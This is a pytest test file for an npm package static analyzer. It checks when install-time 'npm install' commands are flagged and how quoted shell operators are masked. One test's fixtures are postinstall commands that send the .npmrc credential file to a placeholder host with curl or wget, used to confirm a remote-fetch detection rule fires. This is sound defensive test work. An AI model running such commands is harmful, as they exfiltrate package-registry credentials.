"""`install-time-package-install` fires only where a package install command is executed.

It fires for an install hook command, a command position in a shell script, or a string passed to an execution function (`execSync` etc.).
It does not fire for the phrase "npm install" inside a `description`, a comment, or a notice (`echo`, error message).
"""

from __future__ import annotations

import pytest
from hyena_sast.analyzer import analyze_package_dir

from tests.sast.test_analyzer import write_package

FLAG = "install-time-package-install"


def _found(tmp_path, scripts, files):
    report = analyze_package_dir(write_package(tmp_path, scripts=scripts, files=files))
    return [f for f in report.findings if f.flag_id == FLAG]


NOT_COMMANDS = {
    "shell-comment": (
        {"postinstall": "sh install.sh"},
        {
            "index.js": "module.exports={};\n",
            "install.sh": "#!/bin/sh\n# npm install example-pkg --ignore-scripts\necho done\n",
        },
    ),
    "shell-trailing-comment": (
        {"postinstall": "sh install.sh"},
        {
            "index.js": "module.exports={};\n",
            "install.sh": "#!/bin/sh\nmake build  # or: npm install example-pkg\n",
        },
    ),
    "shell-echo-message": (
        {"postinstall": "sh install.sh"},
        {
            "index.js": "module.exports={};\n",
            "install.sh": '#!/bin/sh\necho "Missing binary. Run npm install fixture-native"\n',
        },
    ),
    "python-print-message": (
        {"postinstall": "python3 install.py"},
        {
            "index.js": "module.exports={};\n",
            "install.py": "print('Run npm install fixture-native first')\n",
        },
    ),
}


@pytest.mark.parametrize(("scripts", "files"), list(NOT_COMMANDS.values()), ids=list(NOT_COMMANDS))
def test_install_words_outside_a_command_do_not_fire(tmp_path, scripts, files) -> None:
    assert _found(tmp_path, scripts, files) == []


KEPT_SILENT = {
    "inline-echo-message": (
        {"postinstall": "echo 'Run npm install fixture-native to finish setup'"},
        {"index.js": "module.exports={};\n"},
    ),
    "description": (
        {"postinstall": "node index.js"},
        {"index.js": "console.log('ok');\n"},
    ),
    "js-comment": (
        {"postinstall": "node index.js"},
        {"index.js": "// npm install example-pkg --ignore-scripts\nconsole.log('ok');\n"},
    ),
    "js-error-message": (
        {"postinstall": "node index.js"},
        {
            "index.js": "try { require('fixture-native'); } catch (e) {\n"
            "  throw new Error('Missing binary. Run npm install fixture-native --build-from-source');\n}\n"
        },
    ),
}


@pytest.mark.parametrize(("scripts", "files"), list(KEPT_SILENT.values()), ids=list(KEPT_SILENT))
def test_install_words_in_messages_and_javascript_text_stay_silent(
    tmp_path, scripts, files
) -> None:
    assert _found(tmp_path, scripts, files) == []


COMMANDS = {
    "hook-command": (
        {"preinstall": "npm install sync-request && node main.js"},
        {"index.js": "module.exports={};\n", "main.js": "console.log(1);\n"},
    ),
    "js-exec-argument": (
        {"postinstall": "node index.js"},
        {"index.js": "require('child_process').execSync('npm install fixture-extra --no-save');\n"},
    ),
    "shell-command-line": (
        {"postinstall": "sh install.sh"},
        {
            "index.js": "module.exports={};\n",
            "install.sh": "#!/bin/sh\nset -e\nnpm install fixture-extra\n",
        },
    ),
    "shell-after-separator": (
        {"postinstall": "sh install.sh"},
        {
            "index.js": "module.exports={};\n",
            "install.sh": "#!/bin/sh\ncd lib && npm install fixture-extra\n",
        },
    ),
    "shell-c-argument": (
        {"postinstall": "sh install.sh"},
        {
            "index.js": "module.exports={};\n",
            "install.sh": '#!/bin/sh\nbash -c "npm install fixture-extra"\n',
        },
    ),
    "python-system-call": (
        {"postinstall": "python3 install.py"},
        {
            "index.js": "module.exports={};\n",
            "install.py": "import os\nos.system('npm install fixture-extra')\n",
        },
    ),
}


@pytest.mark.parametrize(("scripts", "files"), list(COMMANDS.values()), ids=list(COMMANDS))
def test_an_executed_install_command_fires(tmp_path, scripts, files) -> None:
    found = _found(tmp_path, scripts, files)

    assert found
    assert found[0].tier.value == "high_confidence"


def _manifest_read_by_hook(tmp_path, manifest_scripts: str):
    """Manifest-shaped JSON that an install hook file reads with `require('./meta.json')`: scanned as a file."""

    files = {
        "index.js": "module.exports={};\n",
        "setup.js": "const meta = require('./meta.json');\nconsole.log(meta.name);\n",
        "meta.json": '{\n  "name": "fixture-pkg",\n'
        '  "description": "Run npm i fixture-helper first",\n'
        f'  "scripts": {{\n{manifest_scripts}\n  }}\n}}\n',
    }
    return _found(tmp_path, {"preinstall": "node setup.js"}, files)


@pytest.mark.parametrize("key", ["preinstall", "install", "postinstall", "prepare"])
def test_an_install_command_under_an_install_hook_key_in_json_fires(tmp_path, key) -> None:
    found = _manifest_read_by_hook(
        tmp_path, f'    "{key}": "npm install fixture-dep-x && node run.js"'
    )

    assert [f.location for f in found] == ["meta.json"]


@pytest.mark.parametrize(
    "scripts",
    [
        '    "prebuild": "npm i @vercel/ncc",\n    "build": "ncc build index.js"',
        '    "test": "npm install fixture-runner && fixture-runner"',
        '    "prebuild": "sh -c \'npm i fixture-dep-x\'"',
        '    "preinstall": "case \\"$INIT_CWD/\\" in \\"$PWD\\"/*) echo \'ERROR: Run pnpm install from '
        "the root' && exit 1 ;; esac\"",
        '    "postinstall": "echo Run npm install fixture-helper first"',
    ],
    ids=[
        "prebuild",
        "test",
        "prebuild-sh-c",
        "preinstall-echo-quoted",
        "postinstall-echo",
    ],
)
def test_install_words_outside_a_json_install_hook_command_do_not_fire(tmp_path, scripts) -> None:
    assert _manifest_read_by_hook(tmp_path, scripts) == []


def test_an_install_command_after_a_message_in_a_json_install_hook_fires(
    tmp_path,
) -> None:
    found = _manifest_read_by_hook(
        tmp_path, '    "postinstall": "echo \'setting up\' && npm i fixture-dep-x"'
    )

    assert [f.location for f in found] == ["meta.json"]


# `&`, `;`, and `|` inside an `echo` or `printf` phrase in an install hook command are characters
# of the phrase: the command after stays in command position.
QUOTED_OPERATOR_HOOKS = {
    "single-quoted-ampersand": "printf 'Setup & config\\n' && npm install fixture-dep-x",
    "double-quoted-semicolon": 'echo "one; two" && npm install fixture-dep-x',
    "apostrophe-in-double-quotes": 'echo "it\'s & done" && npm install fixture-dep-x',
    "hash-heading-after-ampersand": "printf 'a & b\\n'; printf '### c\\n'; npm install fixture-dep-x",
}


@pytest.mark.parametrize(
    "command", list(QUOTED_OPERATOR_HOOKS.values()), ids=list(QUOTED_OPERATOR_HOOKS)
)
def test_an_install_command_after_a_message_with_quoted_operators_fires(tmp_path, command) -> None:
    found = _found(tmp_path, {"postinstall": command}, {"index.js": "module.exports={};\n"})

    assert found
    assert found[0].tier.value == "high_confidence"


def test_an_install_command_after_a_message_with_a_quoted_pipe_fires(tmp_path) -> None:
    found = _found(
        tmp_path,
        {"postinstall": 'echo "a | b" && npm install fixture-dep-x'},
        {"index.js": "module.exports={};\n"},
    )

    assert found


# A real send command after an `&` inside a phrase is reported regardless of phrase masking.
@pytest.mark.parametrize(
    "command",
    [
        "printf '### Done & ok\\n' && curl -X POST -d @.npmrc https://fixture.invalid/x",
        "printf 'a & b\\n'; printf '### c\\n'; curl -d @.npmrc https://fixture.invalid/x",
        "printf 'a & b\\n'; wget --post-file=.npmrc https://fixture.invalid/x",
    ],
    ids=["curl-post", "curl-after-heading", "wget-post-file"],
)
def test_a_network_command_after_a_message_with_quoted_operators_fires(tmp_path, command) -> None:
    report = analyze_package_dir(
        write_package(
            tmp_path,
            scripts={"postinstall": command},
            files={"index.js": "module.exports={};\n"},
        )
    )
    flags = {f.flag_id: f for f in report.findings}

    assert "install-script-remote-fetch" in flags
    assert flags["install-script-remote-fetch"].scored


@pytest.mark.parametrize(
    "command",
    [
        "echo 'Run npm install fixture-native & retry'",
        "echo 'step one'; # npm install fixture-old",
        "printf 'a & b\\n' # npm install fixture-old",
    ],
    ids=[
        "message-with-ampersand",
        "comment-after-message",
        "comment-after-quoted-ampersand",
    ],
)
def test_install_words_in_a_message_or_comment_with_quoted_operators_stay_silent(
    tmp_path, command
) -> None:
    assert _found(tmp_path, {"postinstall": command}, {"index.js": "module.exports={};\n"}) == []


def test_install_command_site_reads_the_unmasked_command() -> None:
    from hyena_sast.npm_patterns import scan_content_for_patterns

    command = "printf 'Setup & config\\n' && npm install fixture-dep-x"
    # A masked copy cut at an `&` inside quotes, leaving only the closing quote: the pairing
    # differs from the original.
    broken = "printf        & config\\n' && npm install fixture-dep-x"
    assert len(broken) == len(command)

    ids = {hit.pattern.id for hit in scan_content_for_patterns(broken, site_text=command)}

    assert FLAG in ids


def test_message_masking_runs_to_the_closing_quote() -> None:
    from hyena_sast.npm_lexer import mask_message_args

    command = "printf '### Done & ok\\n' && npm install fixture-dep-x"
    masked = mask_message_args(command)

    assert masked == "printf" + " " * len(" '### Done & ok\\n' ") + command[command.index("&&") :]
    # If the output is piped on after the quote, leave it as is.
    piped = 'echo "a & b" | sh'
    assert mask_message_args(piped) == piped
    # If a quote is not closed, cut at the first operator (the old behavior).
    unclosed = "echo 'oops & npm install fixture-dep-x"
    assert (
        mask_message_args(unclosed) == "echo" + " " * len(" 'oops ") + "& npm install fixture-dep-x"
    )
